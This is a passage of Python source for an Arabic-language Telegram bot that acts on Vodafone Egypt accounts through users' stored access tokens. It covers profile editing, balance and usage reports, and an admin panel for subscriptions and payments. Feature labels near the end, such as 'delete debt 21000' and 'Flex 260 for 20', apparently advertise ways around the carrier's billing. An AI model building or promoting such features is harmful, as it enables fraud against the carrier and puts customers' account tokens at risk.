        f"✏️ *تعديل الاسم*\n━━━━━━━━━━━━━━━━━━\n"
        f"الاسم الحالي: *{current}*\n\n"
        "ابعت الاسم الأول والأخير (مثال: `محمود حسن`):",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def action_profile_email(update: Update, user_id: int) -> None:
    profile = await _load_profile(user_id)
    if not profile:
        await show_login_screen(update, user_id)
        return
    p = _merge_profile_draft(profile, _profile_draft(user_id))
    set_state(user_id, "profile_email")
    await send_message(
        update, user_id,
        f"📧 *تعديل الإيميل*\n━━━━━━━━━━━━━━━━━━\n"
        f"الإيميل الحالي: `{p.get('email') or '—'}`\n\n"
        "ابعت الإيميل الجديد:",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def action_profile_birth(update: Update, user_id: int) -> None:
    profile = await _load_profile(user_id)
    if not profile:
        await show_login_screen(update, user_id)
        return
    p = _merge_profile_draft(profile, _profile_draft(user_id))
    current = format_ts_to_date(p.get("birth_date")) or "غير محدد"
    set_state(user_id, "profile_birth")
    await send_message(
        update, user_id,
        f"🎂 *تعديل تاريخ الميلاد*\n━━━━━━━━━━━━━━━━━━\n"
        f"المسجّل حالياً: *{current}*\n\n"
        "ابعت التاريخ بالشكل: `YYYY-MM-DD`\nمثال: `1999-05-20`",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def action_profile_gender(update: Update, user_id: int) -> None:
    rows = [
        [InlineKeyboardButton(label, callback_data=f"profile_gender:{code}")]
        for code, label in PROFILE_GENDERS
    ]
    rows.append([back_button("sec_profile")])
    await send_message(
        update, user_id,
        "🚻 *اختيار النوع*\n━━━━━━━━━━━━━━━━━━\nاختار النوع 👇",
        InlineKeyboardMarkup(rows),
    )


async def action_profile_avatar(update: Update, user_id: int) -> None:
    rows: List[List[InlineKeyboardButton]] = []
    row: List[InlineKeyboardButton] = []
    for idx, avatar_id in enumerate(PROFILE_AVATARS, start=1):
        row.append(InlineKeyboardButton(f"🖼️ {idx}", callback_data=f"profile_avatar:{avatar_id}"))
        if len(row) == 4:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append([back_button("sec_profile")])
    await send_message(
        update, user_id,
        "🖼️ *الصورة الرمزية*\n━━━━━━━━━━━━━━━━━━\nاختار الصورة اللي تحبها 👇",
        InlineKeyboardMarkup(rows),
    )


async def handle_profile_gender(update: Update, user_id: int, code: str) -> None:
    if code not in ("Male", "Female"):
        await answer_callback(update, "❌ اختيار غير صحيح.", alert=True)
        return
    _profile_draft(user_id)["gender"] = code
    await answer_callback(update, f"✅ {_gender_label(code)}", alert=False)
    await action_profile_view(update, user_id)


async def handle_profile_avatar(update: Update, user_id: int, avatar_id: str) -> None:
    if avatar_id not in PROFILE_AVATARS:
        await answer_callback(update, "❌ صورة غير متاحة.", alert=True)
        return
    _profile_draft(user_id)["avatar"] = avatar_id
    await answer_callback(update, "✅ تم اختيار الصورة", alert=False)
    await action_profile_view(update, user_id)


async def handle_profile_name(update: Update, user_id: int, text: str) -> None:
    first, last = _split_name(text)
    if not first or len(first) < 2:
        await send_message(
            update, user_id, "❌ ابعت اسم صحيح (حرفين على الأقل).",
            InlineKeyboardMarkup([[cancel_button()]]),
        )
        return
    draft = _profile_draft(user_id)
    draft["first_name"] = first
    draft["last_name"] = last
    clear_state(user_id)
    await send_message(
        update, user_id,
        f"✅ اتسجّل الاسم: *{first} {last}*\nاضغط *حفظ التغييرات* عشان يتطبّق على حسابك.",
        build_profile_menu(),
    )


async def handle_profile_email(update: Update, user_id: int, text: str) -> None:
    email = text.strip()
    if not re.match(r"^[^@\s]+@[^@\s]+\.[^@\s]+$", email):
        await send_message(
            update, user_id, "❌ الإيميل غير صحيح. مثال: `name@example.com`",
            InlineKeyboardMarkup([[cancel_button()]]),
        )
        return
    _profile_draft(user_id)["email"] = email
    clear_state(user_id)
    await send_message(
        update, user_id,
        f"✅ اتسجّل الإيميل: `{email}`\nاضغط *حفظ التغييرات* عشان يتطبّق.",
        build_profile_menu(),
    )


async def handle_profile_birth(update: Update, user_id: int, text: str) -> None:
    raw = text.strip().replace("/", "-").replace(".", "-")
    parsed: Optional[datetime] = None
    for fmt in ("%Y-%m-%d", "%d-%m-%Y", "%d-%m-%y"):
        try:
            parsed = datetime.strptime(raw, fmt)
            break
        except Exception:
            continue
    if not parsed or parsed.year < 1900 or parsed > now_cairo():
        await send_message(
            update, user_id, "❌ تاريخ غير صحيح. استخدم `YYYY-MM-DD` مثال: `1999-05-20`",
            InlineKeyboardMarkup([[cancel_button()]]),
        )
        return
    try:
        birth_ts = int(parsed.replace(tzinfo=CAIRO_TZ).timestamp() * 1000) if CAIRO_TZ else int(parsed.timestamp() * 1000)
    except Exception:
        birth_ts = int(parsed.timestamp() * 1000)
    draft = _profile_draft(user_id)
    draft["birth_date"] = parsed.strftime("%Y-%m-%d")
    draft["birth_ts"] = birth_ts
    clear_state(user_id)
    await send_message(
        update, user_id,
        f"✅ اتسجّل تاريخ الميلاد: *{parsed.strftime('%Y-%m-%d')}*\nاضغط *حفظ التغييرات* عشان يتطبّق.",
        build_profile_menu(),
    )


async def action_profile_save(update: Update, user_id: int) -> None:
    profile = await _load_profile(user_id)
    if not profile:
        await show_login_screen(update, user_id)
        return
    draft = _profile_draft(user_id)
    if not draft:
        await send_message(
            update, user_id,
            "ℹ️ مفيش تعديلات لسه. اختار حقل وعدّله الأول، وبعدها احفظ.",
            build_profile_menu(),
        )
        return
    p = _merge_profile_draft(profile, draft)
    if not p.get("email"):
        await send_message(
            update, user_id,
            "❌ لازم تحدد الإيميل الأول قبل الحفظ (فودافون بتربط الحساب بالإيميل).",
            build_profile_menu(),
        )
        return

    birth_ts = p.get("birth_ts")
    if not birth_ts and p.get("birth_date"):
        raw_bd = p["birth_date"]
        if isinstance(raw_bd, (int, float)):
            birth_ts = int(raw_bd)
        else:
            try:
                dt = datetime.strptime(str(raw_bd)[:10], "%Y-%m-%d")
                birth_ts = int(dt.replace(tzinfo=CAIRO_TZ).timestamp() * 1000) if CAIRO_TZ else int(dt.timestamp() * 1000)
            except Exception:
                birth_ts = None

    await typing(update)
    result = await update_digital_profile(
        profile["user"]["access_token"],
        profile["user"]["phone"],
        first_name=p.get("first_name") or "",
        last_name=p.get("last_name") or "",
        email=p.get("email") or "",
        birth_ts=birth_ts,
        gender=p.get("gender") or "Male",
        avatar_id=p.get("avatar") or "avatar-icon-1",
    )
    log_activity(user_id, "profile_update", str(result.get("success")))
    if result.get("success"):
        ctx_pop(user_id, "profile_draft")
        ctx_pop(user_id, "dash")
    await send_message(
        update, user_id,
        result.get("message", ""),
        InlineKeyboardMarkup([[back_button("sec_profile")], [back_button()]]),
    )


# ==============================================================================
#  7.38  تفاصيل الرصيد / بروفايل الفليكس / النقاط / كتالوج العيلة
# ==============================================================================
async def action_line_balance(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    result = await get_balance_details(user["access_token"], user["phone"], days=30, limit=30)
    if not result.get("success"):
        await send_message(
            update, user_id, result.get("message", "❌"),
            InlineKeyboardMarkup([[back_button("sec_line")]]),
        )
        return
    entries = result.get("entries") or []
    lines = ["🧾 *تفاصيل الرصيد* — آخر 30 يوم", "━━━━━━━━━━━━━━━━━━"]
    if not entries:
        lines.append("ℹ️ مفيش حركة رصيد في الفترة دي.")
    else:
        for e in entries[:20]:
            signed = e.get("signed_amount")
            icon = "➕" if (signed is None or signed >= 0) else "➖"
            amount = fmt_money(e.get("amount")) if e.get("amount") is not None else "—"
            date_part = f" — {e['date']}" if e.get("date") else ""
            refund = " ♻️" if e.get("refundable") else ""
            lines.append(f"{icon} {e['name'][:26]}: *{amount}* ج.م{date_part}{refund}")
        lines.append("━━━━━━━━━━━━━━━━━━")
        lines.append(f"📥 إجمالي الداخل: *{fmt_money(result.get('total_in'))}* ج.م")
        lines.append(f"📤 إجمالي الخارج: *{fmt_money(result.get('total_out'))}* ج.م")
        lines.append(f"📊 الصافي: *{fmt_money(result.get('net'))}* ج.م")
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup([[back_button("sec_line")]]))


async def action_line_flex_profile(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    result = await get_flex_profile(user["access_token"], user["phone"])
    if not result.get("success"):
        await send_message(
            update, user_id, result.get("message", "❌"),
            InlineKeyboardMarkup([[back_button("sec_line")]]),
        )
        return
    items = result.get("items") or []
    lines = ["🧬 *بروفايل الفليكس*", "━━━━━━━━━━━━━━━━━━"]
    if not items:
        lines.append("ℹ️ مفيش باقات فليكس ظاهرة على الخط.")
    for it in items[:15]:
        units = it.get("units") or ""
        lines.append(f"• *{str(it.get('name',''))[:28]}* ({it.get('status') or '—'})")
        if it.get("total") is not None:
            lines.append(
                f"   المتبقي: *{fmt_money(it.get('remaining'))}* / {fmt_money(it.get('total'))} {units}"
            )
            if it.get("percent") is not None:
                lines.append(f"   {progress_bar(it['percent'])}")
        if it.get("end_date"):
            lines.append(f"   📅 ينتهي: {it['end_date']}")
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup([[back_button("sec_line")]]))


async def action_line_loyalty(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    result = await get_loyalty_points(user["access_token"], user["phone"])
    if not result.get("success"):
        await send_message(
            update, user_id, "ℹ️ مفيش نقاط فودافون متاحة للخط حالياً.",
            InlineKeyboardMarkup([[back_button("sec_line")]]),
        )
        return
    points = result.get("points")
    egp = result.get("amount_egp")
    text = (
        "🎁 *نقاط فودافون (Loyalty)*\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"⭐ النقاط: *{fmt_money(points) if points is not None else '—'}*\n"
        f"💰 القيمة: *{fmt_money(egp) if egp is not None else '—'}* ج.م\n"
        f"📌 الحالة: {result.get('status') or '—'}\n"
        f"🆔 الحساب: `{result.get('account_id') or '—'}`\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "💡 النقاط بتتحسب تلقائياً من استهلاكك وبتتقدر بفلوس."
    )
    await send_message(update, user_id, text, InlineKeyboardMarkup([[back_button("sec_line")]]))


def _num(value: Any) -> Optional[float]:
    """تحويل آمن لأي قيمة رقمية (بيتعامل مع القيم النصية زي 13,000)."""
    if value is None or isinstance(value, bool):
        return None
    if isinstance(value, (int, float)):
        return float(value)
    try:
        cleaned = str(value).replace(",", "").strip()
        return float(cleaned) if cleaned else None
    except Exception:
        return None


async def action_line_insights(update: Update, user_id: int) -> None:
    """
    🧠 المستشار الذكي: يحلّل استهلاك الفليكس والرصيد والنقاط ويطلع
    درجة صحة للخط + توقّع لنفاد الفليكس + توصيات مخصّصة لكل مستخدم.
    """
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return

    await typing(update)
    report_raw, flex_raw = await asyncio.gather(
        get_full_report(user["access_token"], user["phone"]),
        get_flex_profile(user["access_token"], user["phone"]),
        return_exceptions=True,
    )
    report = report_raw if isinstance(report_raw, dict) else {}
    flex = flex_raw if isinstance(flex_raw, dict) else {}

    total = remaining = None
    end_date = ""
    main_item = None
    for it in flex.get("items") or []:
        if isinstance(it, dict) and _num(it.get("total")):
            main_item = it
            break
    if main_item:
        total = _num(main_item.get("total"))
        remaining = _num(main_item.get("remaining"))
        end_date = str(main_item.get("end_date") or "")
    if total is None:
        total = _num(report.get("total_flex"))
    if remaining is None:
        remaining = _num(report.get("flex"))

    days_left: Optional[int] = None
    raw_days = report.get("days_left")
    if isinstance(raw_days, (int, float)) and not isinstance(raw_days, bool):
        days_left = max(0, int(raw_days))
    else:
        renewal_text = str(report.get("renewal") or "")
        match = re.search(r"(\d{4}-\d{2}-\d{2})", renewal_text)
        if match:
            try:
                renewal_dt = datetime.strptime(match.group(1), "%Y-%m-%d").date()
                days_left = max(0, (renewal_dt - now_cairo().date()).days)
            except Exception:
                days_left = None
    if not end_date:
        end_date = str(report.get("renewal") or "")

    balance = _num(report.get("balance"))
    due = _num(report.get("due"))
    points = _num(report.get("loyalty_points"))
    points_egp = _num(report.get("loyalty_egp"))

    consumed = None
    remaining_pct: Optional[float] = None
    used_pct: Optional[float] = None
    if total and total > 0 and remaining is not None:
        consumed = max(0.0, total - remaining)
        remaining_pct = max(0.0, min(100.0, remaining / total * 100.0))
        used_pct = 100.0 - remaining_pct

    burn_rate = None
    projected_days = None
    elapsed_days = None
    if consumed is not None and days_left is not None:
        elapsed_days = max(1, 30 - days_left) if days_left <= 30 else 30
        burn_rate = consumed / elapsed_days
        if burn_rate > 0 and remaining is not None:
            projected_days = remaining / burn_rate

    # ---------- درجة صحة الخط ----------
    score = 100.0
    if remaining_pct is not None and remaining_pct < 50:
        score -= (50 - remaining_pct) * 0.6
    if due is not None and due > 0:
        score -= min(25.0, due / 10.0)
    if balance is not None and balance <= 0:
        score -= 10.0
    if days_left is not None and days_left <= 3:
        score -= 10.0
    if projected_days is not None and days_left is not None and projected_days < days_left - 1:
        score -= 15.0
    score = max(0.0, min(100.0, round(score)))

    lines = [
        "🧠 *المستشار الذكي — Smart Insights*",
        "━━━━━━━━━━━━━━━━━━",
        f"🏥 صحة الخط: *{score:.0f}/100*",
        progress_bar(score),
        "━━━━━━━━━━━━━━━━━━",
    ]

    if total and remaining is not None:
        lines.append("📊 *تحليل الفليكس*")
        lines.append(
            f"• المتبقي: *{fmt_money(remaining)}* من {fmt_money(total)}"
        )
        if used_pct is not None:
            lines.append(f"• المستهلك: *{used_pct:.0f}%*")
            lines.append(progress_bar(used_pct))
        if burn_rate is not None and burn_rate > 0:
            lines.append(f"• ⚡ متوسط الاستهلاك: *{fmt_money(burn_rate)}*/يوم")
        if projected_days is not None:
            lines.append(f"• ⏳ الفليكس تكفي: *~{projected_days:.0f} يوم*")
        if days_left is not None:
            lines.append(f"• 📅 التجديد بعد: *{days_left} يوم*")
        if end_date:
            lines.append(f"• 🗓️ تاريخ الانتهاء: {end_date}")
        if (
            projected_days is not None
            and days_left is not None
            and projected_days < days_left - 1
        ):
            lines.append(
                f"⚠️ *تحذير:* الفليكس هتخلص قبل التجديد بحوالي "
                f"*{max(0, days_left - int(projected_days))} يوم*."
            )
        lines.append("")
    else:
        lines.append("ℹ️ بيانات الفليكس مش متاحة حالياً — جرّب بروفايل الفليكس.")
        lines.append("")

    if balance is not None or due is not None or points is not None:
        lines.append("💳 *نظرة سريعة*")
        if balance is not None:
            lines.append(f"• 💰 الرصيد: *{fmt_money(balance)}* ج.م")
        if due is not None:
            lines.append(f"• 💳 المستحق: *{fmt_money(due)}* ج.م")
        if points is not None:
            points_line = f"• 🎁 النقاط: *{fmt_money(points)}*"
            if points_egp is not None:
                points_line += f" (≈ {fmt_money(points_egp)} ج.م)"
            lines.append(points_line)
        lines.append("")

    # ---------- التوصيات ----------
    tips: List[str] = []
    if due is not None and due > 0:
        tips.append("سدّد الرصيد المستحق عشان تتجنب إيقاف الخدمة.")
    if balance is not None and balance <= 5:
        tips.append("اشحن رصيدك عشان تقدر تجدد أو تشتري باقة.")
    if projected_days is not None and days_left is not None and projected_days < days_left - 1:
        tips.append("فعّل باقة إضافية أو استخدم «خصم فليكس فوري» دلوقتي.")
    if remaining_pct is not None and remaining_pct < 15:
        tips.append("الفليكس قرّبت تخلص — اشحن باقة قبل ما تحتاجها.")
    if points_egp is not None and points_egp >= 50:
        tips.append(f"عندك نقاط بقيمة ~{fmt_money(points_egp)} ج.م — استخدمها في الخصومات.")
    if not tips:
        tips.append("كل حاجة تمام 👌 كمّل كده وراجع بروفايل الفليكس من وقت للتاني.")
    lines.append("💡 *توصيات مخصّصة*")
    for idx, tip in enumerate(tips[:5], start=1):
        lines.append(f"{idx}. {tip}")
    lines.append("━━━━━━━━━━━━━━━━━━")
    lines.append("⚡ نصيحة: حدّث التحليل بعد أي شحن أو تفعيل باقة.")

    markup = InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("⚡ خصم فليكس فوري", callback_data="pkg_discount"),
                InlineKeyboardButton("📦 الباقات", callback_data="sec_packages"),
            ],
            [InlineKeyboardButton("🧬 بروفايل الفليكس", callback_data="line_flexprofile")],
            [back_button("sec_line")],
        ]
    )
    log_activity(user_id, "smart_insights", f"score={score:.0f}")
    await send_message(update, user_id, "\n".join(lines), markup)


FAMILY_CATALOG_TIERS = [
    ("511", "فليكس 40"),
    ("513", "فليكس 60"),
    ("515", "فليكس 90"),
    ("517", "فليكس 130"),
    ("523", "فليكس 300"),
]


async def action_family_catalog(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    results = await asyncio.gather(
        *[get_product_offering_details(user["access_token"], user["phone"], tid) for tid, _ in FAMILY_CATALOG_TIERS],
        return_exceptions=True,
    )
    lines = ["🏷️ *كتالوج باقات العيلة*", "━━━━━━━━━━━━━━━━━━"]
    for (tid, label), res in zip(FAMILY_CATALOG_TIERS, results):
        if isinstance(res, dict) and res.get("success"):
            price = f"{fmt_money(res.get('price'))} ج.م" if res.get("price") is not None else "—"
            flex = res.get("flex_quota") or "—"
            members = res.get("family_count") or "—"
            lines.append(f"• *{label}* — {price}\n   🌀 فليكس: {flex} • 👥 أعضاء: {members}")
        else:
            lines.append(f"• *{label}* — غير متاح حالياً")
    lines.append("━━━━━━━━━━━━━━━━━━")
    lines.append("💡 ده كتالوج الباقات المتاح للعيلة على نظامك.")
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup([[back_button("sec_family")]]))


# ==============================================================================
#  القسم 7 (ج) : لوحة تحكم الإدارة (God Mode)
# ==============================================================================


def _admin_guard(user_id: int) -> bool:
    return is_admin(user_id)


# ==============================================================================
#  7.18  الإحصائيات
# ==============================================================================
async def show_admin_stats(update: Update, user_id: int) -> None:
    if not _admin_guard(user_id):
        await answer_callback(update, "⛔ غير مصرح.", alert=True)
        return
    stats = get_stats()
    text = (
        "📊 *إحصائيات مباشرة*\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"👥 إجمالي المستخدمين: *{stats['total_users']}*\n"
        f"🔑 جلسات نشطة: *{stats['active_sessions']}*\n"
        f"📱 أرقام محفوظة: *{stats['saved_numbers']}*\n"
        f"💎 اشتراكات نشطة: *{stats['active_subs']}*\n"
        f"🎁 تجارب مستخدمة: *{stats['trials']}*\n"
        f"⏰ خصومات محجوزة: *{stats['pending_discounts']}*\n"
        f"⚙️ خصومات مثبّتة نشطة: *{stats['fixed_discounts']}*\n"
        f"💳 طلبات دفع معلّقة: *{stats['pending_payments']}*\n"
        f"🚫 محظورين: *{stats['banned']}*\n"
        f"👑 أدمن: *{stats['admins']}*\n"
        f"🎁 إحالات: *{stats['referrals']}*\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🕒 التوقيت: {now_cairo().strftime('%Y-%m-%d %H:%M:%S')}\n"
        f"🧩 الإصدار: {BOT_VERSION}"
    )
    await send_message(
        update, user_id, text,
        InlineKeyboardMarkup(
            [
                [InlineKeyboardButton("🔄 تحديث", callback_data="admin_stats")],
                [InlineKeyboardButton("🔙 رجوع للإدارة", callback_data="admin_panel")],
            ]
        ),
    )


# ==============================================================================
#  7.19  المستخدمين
# ==============================================================================
async def show_admin_users(update: Update, user_id: int, page: int = 0) -> None:
    if not _admin_guard(user_id):
        return
    ids = get_all_user_ids()
    per_page = 15
    total = len(ids)
    chunk = ids[page * per_page:(page + 1) * per_page]
    lines = [f"👥 *المستخدمين* ({total})", "━━━━━━━━━━━━━━━━━━━━━━"]
    if not chunk:
        lines.append("ℹ️ مفيش مستخدمين في الصفحة دي.")
    for uid in chunk:
        u = get_user(uid)
        tag = "🟢" if u else "⚪"
        num = mask_phone(u["phone"]) if u else "—"
        banned = " 🚫" if is_user_banned(uid) else ""
        lines.append(f"{tag} `{uid}` — {num}{banned}")
    rows = []
    detail_row: List[InlineKeyboardButton] = []
    for uid in chunk:
        detail_row.append(InlineKeyboardButton(f"👁️ {uid}", callback_data=f"admin_user:{uid}"))
        if len(detail_row) == 2:
            rows.append(detail_row)
            detail_row = []
    if detail_row:
        rows.append(detail_row)
    nav = []
    if page > 0:
        nav.append(InlineKeyboardButton("⬅️ السابق", callback_data=f"admin_users_p:{page-1}"))
    if (page + 1) * per_page < total:
        nav.append(InlineKeyboardButton("التالي ➡️", callback_data=f"admin_users_p:{page+1}"))
    if nav:
        rows.append(nav)
    rows.append([InlineKeyboardButton("🔙 رجوع للإدارة", callback_data="admin_panel")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def show_admin_user_detail(update: Update, user_id: int, target_id: int) -> None:
    """صفحة تفاصيل مستخدم كاملة (God Mode)."""
    if not _admin_guard(user_id):
        return
    u = get_user(target_id)
    numbers = get_saved_numbers(target_id)
    sub = get_subscription(target_id)
    banned = is_user_banned(target_id)
    refs = get_referral_stats(target_id)
    hist = get_user_history(target_id, 6)

    lines = [f"👤 *بيانات المستخدم* `{target_id}`", "━━━━━━━━━━━━━━━━━━━━━━"]
    if u:
        lines.append(f"📱 الرقم الحالي: `{mask_phone(u['phone'])}`")
        lines.append(f"👤 الاسم: {u.get('account_name') or '—'}")
        try:
            exp_dt = u["token_expiry"]
            alive = "🟢 نشطة" if exp_dt > now_cairo() else "🔴 منتهية"
            lines.append(f"🔑 الجلسة: {alive} (تنتهي {exp_dt.strftime('%Y-%m-%d %H:%M')})")
        except Exception:
            lines.append("🔑 الجلسة: —")
    else:
        lines.append("🔐 مفيش جلسة دخول حالية.")
    lines.append(f"📱 أرقام محفوظة: *{len(numbers)}*")
    if numbers:
        lines.append("   " + " • ".join(mask_phone(n) for n in numbers[:6]))
    if sub:
        try:
            exp_s = datetime.fromisoformat(sub["expiry"]).strftime("%Y-%m-%d %H:%M")
        except Exception:
            exp_s = "—"
        lines.append(f"💎 الاشتراك: {sub.get('status', 'active')} — ينتهي {exp_s}")
    else:
        lines.append("💎 الاشتراك: ❌ مفيش")
    lines.append(f"🎁 دعواته: *{refs['total']}* (مكافآت: {refs['rewarded']})")
    lines.append(f"🚫 محظور: {'نعم' if banned else 'لا'}")
    if hist:
        lines.append("")
        lines.append("📜 *آخر العمليات:*")
        for r in hist:
            label = HISTORY_LABELS.get(str(r.get("action")), str(r.get("action")))
            when = str(r.get("created_at") or "")[:16].replace("T", " ")
            lines.append(f"• {label} — {when}")

    rows = [
        [InlineKeyboardButton("💎 إضافة 30 يوم", callback_data=f"admin_user_sub:{target_id}")],
        [
            InlineKeyboardButton(
                "✅ رفع الحظر" if banned else "🚫 حظر المستخدم",
                callback_data=f"admin_user_ban:{target_id}",
            )
        ],
        [InlineKeyboardButton("🗑️ حذف بيانات المستخدم", callback_data=f"admin_user_del:{target_id}")],
        [InlineKeyboardButton("🔙 المستخدمين", callback_data="admin_users")],
        [InlineKeyboardButton("🔙 رأس الإدارة", callback_data="admin_panel")],
    ]
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


# ==============================================================================
#  7.20  الاشتراكات
# ==============================================================================
async def show_admin_subs(update: Update, user_id: int, show_all: bool = False) -> None:
    if not _admin_guard(user_id):
        return
    subs = list_subscriptions(active_only=not show_all)
    lines = [f"💎 *الاشتراكات* ({len(subs)})", "━━━━━━━━━━━━━━━━━━━━━━"]
    rows = []
    if not subs:
        lines.append("ℹ️ مفيش اشتراكات في القائمة دي.")
    for s in subs[:12]:
        tid = int(s["telegram_id"])
        try:
            exp = datetime.fromisoformat(s["expiry"]).strftime("%Y-%m-%d %H:%M")
        except Exception:
            exp = "—"
        status = s.get("status") or "active"
        icon = {"active": "🟢", "paused": "⏸️", "expired": "🔴"}.get(status, "⚪")
        lines.append(f"{icon} `{tid}` — {s.get('plan','paid')} — {exp}")
        rows.append(
            [
                InlineKeyboardButton(f"➕ {tid}", callback_data=f"admin_sub_add:{tid}"),
                InlineKeyboardButton(f"⏸️ {tid}", callback_data=f"admin_sub_pause:{tid}"),
                InlineKeyboardButton(f"▶️ {tid}", callback_data=f"admin_sub_resume:{tid}"),
            ]
        )
        rows.append(
            [
                InlineKeyboardButton(f"🗑️ حذف {tid}", callback_data=f"admin_sub_del:{tid}"),
                InlineKeyboardButton(f"⏰ +30 يوم {tid}", callback_data=f"admin_sub_ext:{tid}"),
            ]
        )
    rows.append(
        [
            InlineKeyboardButton(
                "👁️ الكل" if not show_all else "🟢 النشط فقط",
                callback_data="admin_subs_all" if not show_all else "admin_subs",
            )
        ]
    )
    rows.append([InlineKeyboardButton("➕ إضافة اشتراك", callback_data="admin_sub_new")])
    rows.append([InlineKeyboardButton("🔙 رجوع للإدارة", callback_data="admin_panel")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


# ==============================================================================
#  7.21  التجارب
# ==============================================================================
async def show_admin_trials(update: Update, user_id: int) -> None:
    if not _admin_guard(user_id):
        return
    trials = list_trials()
    lines = [f"🎁 *التجارب المجانية* ({len(trials)})", "━━━━━━━━━━━━━━━━━━━━━━"]
    rows = []
    if not trials:
        lines.append("ℹ️ مفيش تجارب مستخدمة.")
    for t in trials[:15]:
        tid = int(t["telegram_id"])
        try:
            exp = datetime.fromisoformat(t["expiry"]).strftime("%Y-%m-%d %H:%M")
        except Exception:
            exp = "—"
        lines.append(f"• `{tid}` — ينتهي {exp}")
        rows.append([InlineKeyboardButton(f"🗑️ مسح تجربة {tid}", callback_data=f"admin_trial_del:{tid}")])
    rows.append([InlineKeyboardButton("🔙 رجوع للإدارة", callback_data="admin_panel")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


# ==============================================================================
#  7.22  طلبات الدفع
# ==============================================================================
async def show_admin_payments(update: Update, user_id: int) -> None:
    if not _admin_guard(user_id):
        return
    reqs = list_payment_requests("pending")
    lines = [f"💳 *طلبات الدفع المعلّقة* ({len(reqs)})", "━━━━━━━━━━━━━━━━━━━━━━"]
    rows = []
    if not reqs:
        lines.append("ℹ️ مفيش طلبات معلّقة.")
    for r in reqs[:12]:
        lines.append(
            f"#{r['id']} — `{r['telegram_id']}` — *{r['amount']}* ج.م\n"
            f"   📤 من: `{r['sender']}` — {str(r['created_at'])[:16]}"
        )
        rows.append(
            [
                InlineKeyboardButton(f"✅ قبول #{r['id']}", callback_data=f"admin_pay_ok:{r['id']}"),
                InlineKeyboardButton(f"❌ رفض #{r['id']}", callback_data=f"admin_pay_no:{r['id']}"),
            ]
        )
    rows.append([InlineKeyboardButton("📜 كل الطلبات", callback_data="admin_pay_all")])
    rows.append([InlineKeyboardButton("🔙 رجوع للإدارة", callback_data="admin_panel")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def approve_payment(update: Update, admin_id: int, req_id: int, approve: bool) -> None:
    if not _admin_guard(admin_id):
        return
    req = review_payment_request(req_id, "approved" if approve else "rejected", admin_id)
    if not req:
        await answer_callback(update, "الطلب غير موجود.", alert=True)
        return
    tid = int(req["telegram_id"])
    if approve:
        # الاشتراك الافتراضي 30 يوم
        add_subscription(tid, days=30, plan="paid")
        admin_log("PAYMENT_APPROVED", f"#{req_id} user={tid}")
        try:
            await update.get_bot().send_message(
                chat_id=tid,
                text="✅ *تم تأكيد دفعتك!*\nتم تفعيل اشتراكك لمدة 30 يوم 💙\nاستمتع بكل الخدمات 🚀",
                parse_mode=ParseMode.MARKDOWN,
            )
        except Exception:
            pass
    else:
        admin_log("PAYMENT_REJECTED", f"#{req_id} user={tid}")
        try:
            await update.get_bot().send_message(
                chat_id=tid,
                text="❌ *تم رفض طلب الدفع.*\nتأكد من بيانات التحويل وتواصل مع الدعم.",
                parse_mode=ParseMode.MARKDOWN,
            )
        except Exception:
            pass
    await show_admin_payments(update, admin_id)


# ==============================================================================
#  7.23  مدير الواجهة الديناميكي
# ==============================================================================
UI_ITEMS: List[Tuple[str, str]] = [
    ("sec:packages", "📦 الباقات والعروض"),
    ("sec:system", "🔄 تحويل النظام"),
    ("sec:family", "👨‍👩‍👧‍👦 العيلة و VIP"),
    ("sec:internet", "🌐 باقات الإنترنت"),
    ("sec:line", "⚙️ الخط والرصيد"),
    ("sec:tools", "🛠️ أدوات إضافية"),
    ("sec:account", "🔐 الحساب والاشتراك"),
    ("sec:profile", "👤 الملف الشخصي"),
    ("btn:sys_normal14", "🔁 تحويل 14 قرش (عادي)"),
    ("btn:sys_slow14", "🔐 تحويل 14 قرش (slowAES)"),
    ("btn:sys_debt21000", "🧹 حذف مديونية 21000"),
    ("btn:pkg_flex_2021", "🧬 فليكس 2021"),
    ("btn:pkg_flex_2024", "🧬 فليكس 2024"),
    ("btn:pkg_discount", "⚡ خصم فليكس فوري"),
    ("btn:pkg_discount_book", "⏰ حجز خصم 12:01"),
    ("btn:pkg_flex260", "💥 فليكس 260 بـ 20"),
    ("btn:pkg_flex21000", "🚀 فليكس 21000"),
    ("btn:pkg_note", "📝 قرض باقات"),
    ("btn:pkg_note15", "📝 نوت فليكس 15"),
    ("btn:pkg_riha", "😌 ريح بالك"),
    ("btn:pkg_365", "🎯 عروض 365"),
    ("btn:pkg_dsl_discount", "🌐 خصم راوتر VF DSL"),
    ("btn:pkg_gifts", "🎀 هدايا البوت"),
    ("btn:pkg_autorenew", "♻️ تجديد تلقائي"),
    ("btn:pkg_rollover", "➕ تزويد يومين"),
    ("btn:fam_dashboard", "📊 لوحة العيلة"),
    ("btn:fam_invite", "➕ دعوة عضو"),
    ("btn:fam_flying", "🚀 الطيران VIP"),
    ("btn:fam_accept", "✅ قبول دعوة"),
    ("btn:fam_cancel", "❌ إلغاء دعوة"),
    ("btn:fam_remove", "🗑️ حذف عضو"),
    ("btn:fam_quota", "📈 تعديل نسبة"),
